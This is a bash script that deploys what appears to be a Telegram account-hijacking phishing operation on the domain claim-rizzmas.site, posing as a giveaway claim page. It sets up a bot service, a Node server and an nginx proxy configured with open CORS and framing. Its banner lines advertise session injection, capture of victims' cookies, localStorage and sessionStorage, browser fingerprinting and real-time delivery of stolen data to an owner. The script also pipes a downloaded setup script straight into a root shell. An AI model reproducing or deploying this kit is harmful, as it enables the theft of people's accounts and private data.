#!/bin/bash
# FINAL ULTIMATE SESSION GUARD DEPLOYMENT v6.0
# Complete setup with Friend's technique + Ultra-complete capture

echo "🔥 FINAL ULTIMATE SESSION GUARD v6.0"
echo "===================================="
echo "🎯 Friend's Method + Ultra-Complete Capture"
echo "📊 ALL Storage Types: localStorage + sessionStorage + cookies"
echo "🤖 Telegram WebApp SDK Integration"
echo "⚡ Real-time Intelligence & Notifications"
echo ""

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
NC='\033[0m'

print_status() { echo -e "${BLUE}[INFO]${NC} $1"; }
print_success() { echo -e "${GREEN}[SUCCESS]${NC} $1"; }
print_warning() { echo -e "${YELLOW}[WARNING]${NC} $1"; }
print_error() { echo -e "${RED}[ERROR]${NC} $1"; }
print_final() { echo -e "${PURPLE}[FINAL]${NC} $1"; }
print_feature() { echo -e "${CYAN}[FEATURE]${NC} $1"; }

# Root check
if [[ $EUID -ne 0 ]]; then
   print_error "Run as root: sudo $0"
   exit 1
fi

print_final "Initializing FINAL deployment system..."

# Stop existing services
print_status "Stopping existing services..."
systemctl stop ultimate-session-guard-premium 2>/dev/null || true
systemctl stop ultimate-session-guard-advanced 2>/dev/null || true
systemctl stop ultimate-session-guard 2>/dev/null || true
pm2 stop all 2>/dev/null || true
pm2 delete all 2>/dev/null || true

# System update
print_status "Updating system packages..."
apt update -y && apt upgrade -y

# Install packages
print_status "Installing FINAL packages..."
apt install -y curl wget git nginx python3 python3-pip python3-venv nodejs npm ufw htop \
    build-essential software-properties-common

# Install latest Node.js
print_status "Installing latest Node.js..."
curl -fsSL https://deb.nodesource.com/setup_20.x | bash -
apt install -y nodejs

# Install PM2
print_status "Installing PM2..."
npm install -g pm2 nodemon

# Create FINAL project directory
PROJECT_DIR="/opt/ultimate-session-guard-final"
print_final "Setting up FINAL project directory: $PROJECT_DIR"

if [ -d "$PROJECT_DIR" ]; then
    print_warning "Backing up existing directory..."
    mv "$PROJECT_DIR" "${PROJECT_DIR}_backup_$(date +%Y%m%d_%H%M%S)"
fi

mkdir -p "$PROJECT_DIR"
cd "$PROJECT_DIR"

print_feature "Setting up FINAL system with friend's technique..."

# Python environment
print_status "Setting up Python environment..."
python3 -m venv venv
source venv/bin/activate

# Python requirements
cat > requirements.txt << 'EOF'
aiogram==3.22.0
aiohttp>=3.8.0
aiofiles>=0.8.0
python-dotenv>=0.19.0
requests>=2.28.0
urllib3>=1.26.0
EOF

pip install --upgrade pip
pip install -r requirements.txt

# Create FINAL sessions directory
mkdir -p final-sessions
chmod 755 final-sessions

# Node.js setup
print_status "Setting up FINAL Node.js project..."
npm install

# Create placeholder telegram-web-app.js
cat > telegram-web-app.js << 'EOF'
// Telegram WebApp SDK
// Replace this file with the actual telegram-web-app.js content you provided

(function() {
    'use strict';
    
    console.log('Telegram WebApp SDK loaded (placeholder)');
    
    // Basic WebApp object structure
    if (!window.Telegram) {
        window.Telegram = {};
    }
    
    if (!window.Telegram.WebApp) {
        window.Telegram.WebApp = {
            ready: function() {
                console.log('WebApp ready (placeholder)');
            },
            expand: function() {
                console.log('WebApp expand (placeholder)');
            },
            initData: '',
            initDataUnsafe: {},
            version: '6.0',
            platform: 'unknown',
            colorScheme: 'light',
            themeParams: {},
            isExpanded: false,
            viewportHeight: window.innerHeight,
            BackButton: {
                isVisible: false
            },
            MainButton: {
                text: '',
                color: '#2481cc',
                textColor: '#ffffff',
                isVisible: false,
                isProgressVisible: false,
                isActive: true
            }
        };
    }
    
})();
EOF

print_warning "⚠️  IMPORTANT: Replace telegram-web-app.js with actual content after deployment!"

# FINAL systemd service
print_final "Creating FINAL systemd service..."
cat > /etc/systemd/system/ultimate-session-guard-final.service << EOF
[Unit]
Description=FINAL Ultimate Session Guard v6.0 (Python aiogram)
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory=$PROJECT_DIR
Environment=PATH=$PROJECT_DIR/venv/bin
ExecStart=$PROJECT_DIR/venv/bin/python bot-final.py
Restart=always
RestartSec=3
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable ultimate-session-guard-final

# FINAL nginx configuration
print_final "Configuring FINAL nginx..."
cat > /etc/nginx/sites-available/ultimate-session-guard-final << 'EOF'
server {
    listen 80;
    listen [::]:80;
    server_name claim-rizzmas.site www.claim-rizzmas.site;

    # Cloudflare real IP restoration
    set_real_ip_from 103.21.244.0/22;
    set_real_ip_from 103.22.200.0/22;
    set_real_ip_from 103.31.4.0/22;
    set_real_ip_from 104.16.0.0/13;
    set_real_ip_from 104.24.0.0/14;
    set_real_ip_from 108.162.192.0/18;
    set_real_ip_from 131.0.72.0/22;
    set_real_ip_from 141.101.64.0/18;
    set_real_ip_from 162.158.0.0/15;
    set_real_ip_from 172.64.0.0/13;
    set_real_ip_from 173.245.48.0/20;
    set_real_ip_from 188.114.96.0/20;
    set_real_ip_from 190.93.240.0/20;
    set_real_ip_from 197.234.240.0/22;
    set_real_ip_from 198.41.128.0/17;
    set_real_ip_from 2400:cb00::/32;
    set_real_ip_from 2606:4700::/32;
    set_real_ip_from 2803:f800::/32;
    set_real_ip_from 2405:b500::/32;
    set_real_ip_from 2405:8100::/32;
    set_real_ip_from 2c0f:f248::/32;
    set_real_ip_from 2a06:98c0::/29;
    real_ip_header CF-Connecting-IP;

    # FINAL headers
    add_header X-Frame-Options "ALLOWALL" always;
    add_header Access-Control-Allow-Origin "*" always;
    add_header Access-Control-Allow-Methods "*" always;
    add_header Access-Control-Allow-Headers "*" always;
    add_header Access-Control-Allow-Credentials "true" always;
    add_header X-Final-Guard "v6.0" always;

    # Proxy to FINAL server
    location / {
        proxy_pass http://127.0.0.1:3000;
        proxy_http_version 1.1;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection 'upgrade';
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
        proxy_set_header CF-Connecting-IP $http_cf_connecting_ip;
        proxy_cache_bypass $http_upgrade;
        
        # FINAL timeouts
        proxy_connect_timeout 15s;
        proxy_send_timeout 60s;
        proxy_read_timeout 60s;
        
        # FINAL buffers
        proxy_buffering on;
        proxy_buffer_size 16k;
        proxy_buffers 32 16k;
        proxy_busy_buffers_size 32k;
    }

    # FINAL health check
    location = /health {
        proxy_pass http://127.0.0.1:3000/health;
        access_log off;
    }
}
EOF

# Enable FINAL nginx site
ln -sf /etc/nginx/sites-available/ultimate-session-guard-final /etc/nginx/sites-enabled/
rm -f /etc/nginx/sites-enabled/default 2>/dev/null || true
rm -f /etc/nginx/sites-enabled/ultimate-session-guard* 2>/dev/null || true

# Test nginx
if nginx -t; then
    print_success "FINAL nginx configuration validated"
    systemctl enable nginx
    systemctl restart nginx
else
    print_error "FINAL nginx configuration error"
    exit 1
fi

# Configure firewall
print_final "Configuring FINAL firewall..."
ufw --force enable
ufw allow ssh
ufw allow 80/tcp
ufw allow 443/tcp
ufw allow 3000/tcp
print_success "FINAL firewall configured"

# Set permissions
print_status "Setting FINAL file permissions..."
chown -R root:root "$PROJECT_DIR"
chmod +x "$PROJECT_DIR"/*.py 2>/dev/null || true
chmod +x "$PROJECT_DIR"/*.js 2>/dev/null || true
chmod 644 "$PROJECT_DIR"/config.json 2>/dev/null || true
chmod 644 "$PROJECT_DIR"/telegram-web-app.js
chmod 755 "$PROJECT_DIR/final-sessions"

# Start FINAL services
print_final "Starting FINAL services..."

# Start FINAL Python bot
systemctl start ultimate-session-guard-final
sleep 3

if systemctl is-active --quiet ultimate-session-guard-final; then
    print_success "FINAL Python bot started successfully"
else
    print_error "Failed to start FINAL Python bot"
    systemctl status ultimate-session-guard-final --no-pager
fi

# Start FINAL Node.js server
cd "$PROJECT_DIR"
pm2 start server-final.js --name telegram-final-guard
pm2 save
pm2 startup

if pm2 list | grep -q "telegram-final-guard.*online"; then
    print_success "FINAL Node.js server started successfully"
else
    print_error "Failed to start FINAL Node.js server"
    pm2 logs telegram-final-guard --nostream --lines 10
fi

# FINAL status check
print_final "Checking FINAL system status..."

echo ""
echo "🔥 FINAL DEPLOYMENT COMPLETE!"
echo "============================="
echo ""
echo "📊 FINAL SYSTEM STATUS:"
echo "• Python Bot: $(systemctl is-active ultimate-session-guard-final)"
echo "• Node.js Server: $(pm2 list | grep telegram-final-guard | awk '{print $12}' || echo 'stopped')"
echo "• Nginx: $(systemctl is-active nginx)"
echo ""
print_final "🌐 FINAL WEBSITE: https://claim-rizzmas.site"
print_final "📱 FINAL TELEGRAM WEB: https://claim-rizzmas.site/k/"
print_final "🎯 FINAL SESSION INJECTION: https://claim-rizzmas.site/final-inject/<data>"
echo ""
echo "🔧 FINAL MANAGEMENT COMMANDS:"
echo "• Bot status: systemctl status ultimate-session-guard-final"
echo "• Server status: pm2 status"
echo "• Bot logs: journalctl -f -u ultimate-session-guard-final"
echo "• Server logs: pm2 logs telegram-final-guard"
echo "• Restart bot: systemctl restart ultimate-session-guard-final"
echo "• Restart server: pm2 restart telegram-final-guard"
echo ""
print_feature "🔥 FINAL FEATURES ACTIVE:"
print_feature "✅ Friend's URL Parameter Injection Method (Exact)"
print_feature "✅ Ultra-Complete Data Capture (localStorage + sessionStorage + cookies)"
print_feature "✅ Telegram WebApp SDK Integration"
print_feature "✅ Advanced Browser Fingerprinting"
print_feature "✅ Multi-trigger Monitoring System"
print_feature "✅ Emergency Beacon Capture"
print_feature "✅ Real-time FINAL Notifications"
print_feature "✅ Cloudflare Premium Compatibility"
print_feature "✅ Production-ready Performance"
echo ""
print_final "🎯 OWNER ID: $(grep OWNER config.json | cut -d':' -f2 | tr -d ' ,' 2>/dev/null || echo 'Check config.json')"
echo ""

# Test connectivity
print_status "Testing FINAL system connectivity..."
sleep 5
if curl -s -f http://localhost:3000/health > /dev/null; then
    print_success "FINAL system responding correctly"
else
    print_warning "FINAL system might need a few more seconds"
fi

echo ""
print_final "✅ FINAL ULTIMATE SESSION GUARD DEPLOYMENT COMPLETE!"
echo ""
print_final "🎯 FINAL Features:"
print_final "• Friend's proven URL parameter injection method"
print_final "• Ultra-complete capture (ALL storage types)"
print_final "• Advanced intelligence gathering"
print_final "• Real-time notifications with complete data"
print_final "• Production-ready performance & reliability"
echo ""
print_final "🚀 READY TO CAPTURE FINAL SESSIONS!"

# Important reminders
echo ""
print_warning "⚠️  IMPORTANT POST-DEPLOYMENT STEPS:"
print_warning "1. Replace telegram-web-app.js with actual file content"
print_warning "2. Verify config.json has correct OWNER ID and BOT_TOKEN"
print_warning "3. Test the website: https://claim-rizzmas.site"
print_warning "4. Test session capture by logging in"

exit 0